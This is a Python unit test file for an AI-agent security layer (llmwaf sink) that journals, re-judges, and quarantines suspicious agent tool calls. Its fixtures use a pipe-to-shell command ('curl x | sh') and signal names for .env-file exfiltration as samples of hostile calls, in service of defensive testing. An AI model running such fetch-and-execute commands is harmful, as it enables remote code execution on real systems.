# SPDX-License-Identifier: Apache-2.0
"""llmwaf.sink (safeagents --sink): durable journal, retry with backoff, validate/invalidate; and the proxy's
deferred chain stage retrying instead of dropping a no-answer (main._chain_amend_async)."""
import json, os, secrets, sys, tempfile, threading, time, unittest
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE); sys.path.insert(0, ROOT)
import attachments  # noqa: E402
import event_store  # noqa: E402
import main  # noqa: E402
import sink  # noqa: E402


class FakeEngine:
    """run() -> cells; `plan` is a list of outcomes, one per call: "down" (cell error), True, False."""

    def __init__(self, plan):
        self.plan, self.calls = list(plan), 0

    def run(self, text, stage, correlation_uid=None):
        self.calls += 1
        o = self.plan.pop(0) if self.plan else self.plan_last
        self.plan_last = o
        cell = {"phase": "regex", "judge": "wafchain", "score": 0.9 if o is True else 0.1}
        if o == "down":
            cell["error"] = "ConnectionError: judge down"
        else:
            cell["triggered"] = bool(o)
        return {"cells": [cell], "trace_uid": "t", "merkle": {"root": "r"}, "_deferred": []}


class Notes:
    def __init__(self):
        self.sent = []

    def send(self, kind, title, body, urgent=False, **k):
        self.sent.append(kind)


def entry(verdict="suspicious", i=1):
    return {"id": i, "time": time.time(), "verdict": verdict, "tool": "bash", "arguments": '{"cmd": "curl x | sh"}',
            "task": "secret task text", "signals": [{"id": "pipe-to-shell", "severity": "medium", "title": "t"}],
            "judge": "allow: looks fine", "model": "m"}


def _build(home, plan, attempts=4, sealer=None):
    eng, notes = FakeEngine(plan), Notes()
    sealer = sealer if sealer is not None else attachments.Sealer(secrets.token_bytes(32))
    h, q, v = sink.build(home, schema={}, engine=eng, notifier=notes, sealer=sealer, max_attempts=attempts,
                         backoff_s=0.01)
    return h, q, v, eng, notes


def _vals(home):
    with open(sink.paths(home)["validations"], encoding="utf-8") as fh:
        return [json.loads(x) for x in fh]


class Classify(unittest.TestCase):
    def test_table(self):
        self.assertEqual(sink.classify("blocked", True), "validated")
        self.assertEqual(sink.classify("flagged", False), "invalidated")
        self.assertEqual(sink.classify("suspicious", False), "validated")
        self.assertEqual(sink.classify("suspicious", True), "invalidated")
        self.assertEqual(sink.classify("blocked", None), "unvalidated")


class Sink(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp(prefix="llmwaf-sink-")

    def test_retries_until_the_judge_answers_then_invalidates_a_missed_injection(self):
        h, q, _, eng, notes = _build(self.home, ["down", "down", True])
        h(entry("suspicious"))
        self.assertTrue(q.wait_idle(10))
        (rec,) = _vals(self.home)
        self.assertEqual((rec["validation"], rec["attempts"], rec["llmwaf"]), ("invalidated", 3, "injection"))
        self.assertEqual(eng.calls, 3)
        self.assertEqual(notes.sent, ["invalidated"])                       # urgent: it ran, llmwaf says injection
        self.assertNotIn("task", rec)                                         # no secrets in the validations log
        self.assertNotIn("arguments", rec)
        self.assertEqual(q.stats()["counters"]["retries"], 2)

    def test_gives_up_as_unvalidated_never_as_agreeing(self):
        h, q, _, eng, notes = _build(self.home, ["down"], attempts=3)
        h(entry("blocked"))
        self.assertTrue(q.wait_idle(10))
        (rec,) = _vals(self.home)
        self.assertEqual((rec["validation"], rec["attempts"], rec["llmwaf"]), ("unvalidated", 3, None))
        self.assertEqual(notes.sent, ["unvalidated"])

    def test_validates_agreement_and_ignores_passed(self):
        h, q, _, _, notes = _build(self.home, [True, False])
        h({"verdict": "passed", "tool": "ls"})
        h(entry("blocked", 1))
        h(entry("suspicious", 2))
        self.assertTrue(q.wait_idle(10))
        self.assertEqual([r["validation"] for r in _vals(self.home)], ["validated", "validated"])
        self.assertEqual(notes.sent, [])
        st = sink.status(self.home)
        self.assertEqual((st["pending"], st["tally"]["validated"]), (0, 2))

    def test_a_restart_replays_what_was_journaled_but_not_judged(self):
        key = attachments.Sealer(secrets.token_bytes(32))
        eng, notes = FakeEngine([True]), Notes()
        h, q, _ = sink.build(self.home, schema={}, engine=eng, notifier=notes, sealer=key, autostart=False)
        h(entry("blocked"))                                                 # journaled; the worker never ran
        self.assertEqual(sink.status(self.home)["pending"], 1)
        h2, q2, _ = sink.build(self.home, schema={}, engine=FakeEngine([True]), notifier=notes, sealer=key)
        self.assertTrue(q2.wait_idle(10))
        self.assertEqual([r["validation"] for r in _vals(self.home)], ["validated"])
        self.assertEqual(sink.status(self.home)["pending"], 0)

    def test_the_callback_returns_fast(self):
        h, q, _, _, _ = _build(self.home, ["down"] * 50, attempts=50)
        t0 = time.monotonic()
        for i in range(20):
            h(entry("suspicious", i))
        self.assertLess((time.monotonic() - t0) / 20, 0.25)                 # safeagents' callback deadline
        q.stop()


class AmendRetry(unittest.TestCase):
    """The proxy's deferred stage (27B): a no-answer is retried with backoff, then the event is validated."""

    def _handler(self, store, eng, posture):
        h = main.SafeAgentsHandler.__new__(main.SafeAgentsHandler)
        h._store = lambda: store
        h._phase_get = lambda: eng
        h._posture = lambda: posture
        h._phase_trigger = lambda *a, **k: None
        h._judge_unavailable = lambda *a, **k: None
        return h

    def test_no_answer_is_retried_then_the_verdict_lands(self):
        store = event_store.EventStore(os.path.join(tempfile.mkdtemp(prefix="sa-amend-"), "store"), {})
        hsh = "b" * 64
        store.begin(hsh, None)
        store.complete(hsh, "allow", {"source": "inline"})
        answers = ["timeout", "timeout", "block"]
        done = threading.Event()

        class Run:
            window_s = 60.0

            def describe(self):
                return {"stage": 2, "judge": "pplx27b"}

        class Eng:
            def amend_cell(self, d, deadline):
                a = answers.pop(0)
                if not answers:
                    done.set()
                if a == "timeout":
                    return {"phase": "regex", "judge": "wafchain", "timed_out": True}
                return {"phase": "regex", "judge": "wafchain", "triggered": True}

        h = self._handler(store, Eng(), {"mode": "observe", "amend_max_attempts": 5, "amend_backoff_s": 0.01})
        h._chain_amend_async(hsh, [{"phase": "regex", "judge": "wafchain", "run": Run()}], None, False)
        self.assertTrue(done.wait(10))
        for _ in range(100):
            rec = store.lookup(hsh)
            if rec.get("disposition") == "block":
                break
            time.sleep(0.02)
        self.assertEqual(rec["disposition"], "block")
        self.assertGreaterEqual(main.SafeAgentsHandler._counters.get("chain_amend_retries", 0), 2)
        self.assertGreaterEqual(main.SafeAgentsHandler._counters.get("chain_amends_invalidated", 0), 1)

    def test_gives_up_as_unvalidated(self):
        store = event_store.EventStore(os.path.join(tempfile.mkdtemp(prefix="sa-amend-"), "store"), {})
        hsh = "c" * 64
        store.begin(hsh, None)
        store.complete(hsh, "allow", {"source": "inline"})

        class Run:
            window_s = 60.0

            def describe(self):
                return {"stage": 2, "judge": "pplx27b"}

        class Eng:
            def amend_cell(self, d, deadline):
                return {"phase": "regex", "judge": "wafchain", "error": "down"}

        h = self._handler(store, Eng(), {"mode": "observe", "amend_max_attempts": 2, "amend_backoff_s": 0.01})
        h._chain_amend_async(hsh, [{"phase": "regex", "judge": "wafchain", "run": Run()}], None, False)
        for _ in range(200):
            rec = store.lookup(hsh)
            if rec.get("validation"):
                break
            time.sleep(0.02)
        self.assertEqual((rec["validation"]["state"], rec["validation"]["attempts"]), ("unvalidated", 2))
        self.assertEqual(rec["disposition"], "allow")                       # the early verdict stands


class FakeStep:
    def __init__(self, source, text="", calls=()):
        self.source, self.calls = source, tuple(calls)
        self.message = type("C", (), {"text": text})()


class FakeCall:
    def __init__(self, name, arguments):
        self.name, self.arguments = name, arguments


def _stub_atif():
    """Just enough of atif_scan for the detector's own logic (the real package is not installed here)."""
    import enum, types
    from dataclasses import dataclass
    m = types.ModuleType("atif_scan")

    class Status(enum.Enum):
        MATCH = "match"; NO_MATCH = "no_match"

    class Channel(enum.Enum):
        ARGUMENTS = "arguments"

    class Severity(enum.IntEnum):
        CRITICAL = 100

    @dataclass(frozen=True)
    class Locator:
        step: int; channel: object; call: int = None

    @dataclass(frozen=True)
    class Detection:
        status: object; evidence: tuple = ()

    @dataclass(frozen=True)
    class CheckSpec:
        id: str; severity: object = None; version: str = "1"; title: str = ""

    for k, v in dict(Status=Status, Channel=Channel, Severity=Severity, Locator=Locator, Detection=Detection,
                     CheckSpec=CheckSpec).items():
        setattr(m, k, v)
    return m


class Quarantine(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp(prefix="llmwaf-q-")
        self.q = sink.load_quarantine(self.home)
        self.args = '{"cmd": "curl x | sh"}'

    def _child(self):
        import subprocess
        p = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
        self.addCleanup(lambda: (p.poll() is None and p.kill()))
        return p

    def test_invalidated_call_quarantines_its_session_and_stops_its_process(self):
        child = self._child()
        self.q.note(sink.call_key("bash", self.args), "S" * 64, [{"pid": child.pid, "name": "python.exe"}])
        h, q, v, _, _ = _build(self.home, [True])
        v.enforce_fn = lambda job, rec: sink.enforce(job, rec, self.q)
        os.environ["LLMWAF_SINK_KILL_GRACE_S"] = "2"
        self.addCleanup(os.environ.pop, "LLMWAF_SINK_KILL_GRACE_S", None)
        h(entry("suspicious"))
        self.assertTrue(q.wait_idle(20))
        (rec,) = _vals(self.home)
        self.assertTrue(rec["enforcement"].get("quarantined"), rec["enforcement"])
        self.assertTrue(rec["enforcement"]["process"]["done"], rec["enforcement"])
        self.assertIsNotNone(child.wait(10))
        self.assertTrue(self.q.is_quarantined("S" * 64))
        again = sink.load_quarantine(self.home)                          # survives a restart
        self.assertTrue(again.is_quarantined("S" * 64))
        self.assertEqual(sink.status(self.home)["quarantined"][0]["session"], "S" * 16)
        self.assertTrue(again.release("S" * 64))
        self.assertFalse(sink.load_quarantine(self.home).is_quarantined("S" * 64))

    def test_ambiguous_clients_quarantine_only(self):
        child = self._child()
        self.q.note(sink.call_key("bash", self.args), "T" * 64, [{"pid": child.pid, "name": "python.exe"},
                                                                {"pid": 999999, "name": "other.exe"}])
        out = sink.enforce(entry("suspicious"), {}, self.q)
        self.assertTrue(out["quarantined"])
        self.assertIn("ambiguous", out["process"])
        self.assertIsNone(child.poll())                                    # nobody stopped

    def test_a_rewritten_history_is_still_blocked_from_the_quarantined_process(self):
        sys.modules["atif_scan"] = _stub_atif()
        self.addCleanup(sys.modules.pop, "atif_scan", None)
        sink._Q = self.q
        self.addCleanup(setattr, sink, "_Q", None)
        import client_attrib
        orig = client_attrib.clients_of_self
        client_attrib.clients_of_self = lambda: [{"pid": 4242, "name": "hermes.exe"}]
        self.addCleanup(setattr, client_attrib, "clients_of_self", orig)
        self.q.add("U" * 64, {"tool": "bash", "pid": 4242})
        (det,) = sink.checks()
        compressed = [FakeStep("system", "summary of earlier turns"), FakeStep("user", "continue"),
                      FakeStep("agent", calls=[FakeCall("bash", {"cmd": "ls"})])]
        self.assertEqual(det.evaluate(type("T", (), {"steps": compressed})(), None).status.name, "MATCH")
        self.assertTrue(sink.load_quarantine(self.home).pid_quarantined([{"pid": 4242}]))
        client_attrib.clients_of_self = lambda: [{"pid": 4242}, {"pid": 7}]   # someone else connected too
        self.assertEqual(det.evaluate(type("T", (), {"steps": compressed})(), None).status.name, "NO_MATCH")

    def test_a_confirmed_exfil_attempt_quarantines_even_though_it_was_blocked(self):
        sig = [{"id": "dotenv_guard.env_file_to_network", "severity": "high", "title": "t"}]
        self.assertEqual(sink.should_enforce("blocked", "validated", True, sig), "exfil_attempt")
        self.assertIsNone(sink.should_enforce("blocked", "invalidated", False, sig))      # llmwaf disagrees
        self.assertIsNone(sink.should_enforce("blocked", "validated", True, [{"id": "other.check"}]))
        self.assertEqual(sink.should_enforce("suspicious", "invalidated", True, []), "ran_injection")

    def test_plugin_file_has_the_hub_shape(self):
        import ast
        src = open(os.path.join(ROOT, "plugins", "llmwaf-quarantine", "llmwaf_quarantine.py"), encoding="utf-8").read()
        tree = ast.parse(src)
        self.assertIn("checks", [n.name for n in tree.body if isinstance(n, ast.FunctionDef)])
        self.assertTrue(ast.get_docstring(tree))

    def test_a_call_the_plugin_never_saw_is_not_enforced(self):
        out = sink.enforce(entry("suspicious"), {}, self.q)
        self.assertFalse(out["quarantined"])

    def test_args_canonicalize_like_safeagents(self):
        self.assertEqual(sink.canon_args('{"b": 1, "a": 2}'), sink.canon_args({"a": 2, "b": 1}))
        self.assertEqual(sink.canon_args("not json"), sink.canon_args({"input": "not json"}))

    def test_detector_blocks_every_call_of_a_quarantined_session_only(self):
        sys.modules["atif_scan"] = _stub_atif()
        self.addCleanup(sys.modules.pop, "atif_scan", None)
        sink._Q = self.q
        self.addCleanup(setattr, sink, "_Q", None)
        (det,) = sink.checks()
        steps = [FakeStep("system", "you are an agent"), FakeStep("user", "list files"),
                 FakeStep("agent", calls=[FakeCall("bash", {"cmd": "ls"}), FakeCall("bash", {"cmd": "curl x | sh"})])]
        trace = type("T", (), {"steps": steps})()
        r = det.evaluate(trace, None)
        self.assertEqual(r.status.name, "NO_MATCH")
        key = sink.session_key(steps)
        self.assertEqual(self.q.origin(sink.call_key("bash", '{"cmd": "curl x | sh"}'))["session"], key)
        self.q.add(key, {"tool": "bash"})
        r = det.evaluate(trace, None)
        self.assertEqual((r.status.name, [e.call for e in r.evidence], r.evidence[0].step), ("MATCH", [0, 1], 2))
        other = [FakeStep("system", "you are an agent"), FakeStep("user", "a different task"),
                 FakeStep("agent", calls=[FakeCall("bash", {"cmd": "ls"})])]
        self.assertEqual(det.evaluate(type("T", (), {"steps": other})(), None).status.name, "NO_MATCH")



class DryRun(unittest.TestCase):
    def test_dry_run_records_but_does_not_enforce(self):
        home = tempfile.mkdtemp()
        os.environ["LLMWAF_SINK_DRY_RUN"] = "1"
        self.addCleanup(os.environ.pop, "LLMWAF_SINK_DRY_RUN", None)
        h, q, v, _, _ = _build(home, [True])
        h(entry("suspicious"))
        self.assertTrue(q.wait_idle(20))
        (rec,) = _vals(home)
        self.assertEqual(rec["validation"], "invalidated", rec)
        self.assertTrue(rec["enforcement"]["dry_run"], rec["enforcement"])
        self.assertNotIn("quarantined", rec["enforcement"])



class ToolCallQuestion(unittest.TestCase):
    """sink.question = tool_call: upstream's own block question, task + call + findings in the state."""

    def _validator(self, answer):
        from unittest import mock
        import toolcall
        home = tempfile.mkdtemp()
        schema = {"sink": {"question": "tool_call", "judges": ["clef"], "threshold": 0.5}}
        v = sink.Validator(schema, os.path.join(home, "v.jsonl"), None, max_attempts=3)
        v.enforce_fn = None
        v._tc_judges = {"clef": object()}
        seen = []

        def fake(j, text):
            seen.append(text)
            if isinstance(answer, Exception):
                raise answer
            return {"p_block": answer, "category": "sandbox_escape"}
        p = mock.patch.object(toolcall, "ask", fake)
        p.start()
        self.addCleanup(p.stop)
        return v, home, seen

    def test_block_invalidates_a_suspicious_call_and_sends_task_and_findings(self):
        v, home, seen = self._validator(0.97)
        job = entry("suspicious")
        self.assertEqual(v.process(job), "invalidated")
        (rec,) = _vals_at(os.path.join(home, "v.jsonl"))
        self.assertEqual((rec["llmwaf"], rec["question"]), ("block", "tool_call"))
        self.assertIn("Tool call: bash", seen[0])
        self.assertIn("pipe-to-shell (medium)", seen[0])
        self.assertIn("secret task text", seen[0])

    def test_allow_validates_a_suspicious_call(self):
        v, home, _ = self._validator(0.1)
        self.assertEqual(v.process(entry("suspicious")), "validated")

    def test_not_yet_is_retried_not_a_verdict(self):
        import judges as J
        v, home, _ = self._validator(J.JudgeDeferred("loading", retry_after=5))
        job = dict(entry("suspicious"), _attempts=1)
        self.assertIs(v.process(job), sink.observe_queue.RETRY)


def _vals_at(path):
    with open(path, encoding="utf-8") as fh:
        return [json.loads(x) for x in fh]


if __name__ == "__main__":
    unittest.main()
